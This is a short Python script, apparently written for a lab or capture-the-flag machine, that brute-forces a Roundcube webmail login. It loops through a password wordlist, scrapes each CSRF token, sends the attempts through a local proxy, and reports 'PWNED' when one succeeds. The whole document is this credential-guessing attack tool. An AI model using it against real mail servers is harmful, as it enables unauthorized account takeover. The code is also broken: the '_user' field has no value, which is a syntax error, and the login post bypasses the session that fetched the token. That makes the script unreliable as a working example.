import requests
from bs4 import BeautifulSoup
import time

url = "http://<IP_MACHINE>/roundcube/?_task=login"
user = "REDACTED"

with open("passwords.txt", "r", encoding="utf-8") as f:
    passwords = [line.strip() for line in f if line.strip()]

for i in passwords:
    time.sleep(10)
    sesh = requests.session()
    r = sesh.get(url)
    r.raise_for_status()
    # 2. Extract the CSRF token
    soup = BeautifulSoup(r.text, "html.parser")   
    token = soup.find("input", {"name": "_token"})["value"]
    cookie = sesh.cookies.get("roundcube_sessid")
    cook = {
        "roundcube_sessid":cookie
    }
    data = {
    "_token": token,
    "task":"login",
    "_action":"login",
    "_timezone":"",
    "_url":"",
    "_user":,
    "_pass":f"{i}"
    }
    proxy = {"http":"http://127.0.0.1:8080"}
    test = requests.post(url, data=data, cookies=cook, proxies=proxy)
    print(f"[-] Trying: {i} | status {test.status_code} and {token}", end="\r")
    if test.status_code != 401:
        print(f"[!] PWNED: {i} : CSRF_token {token}")
        break
    

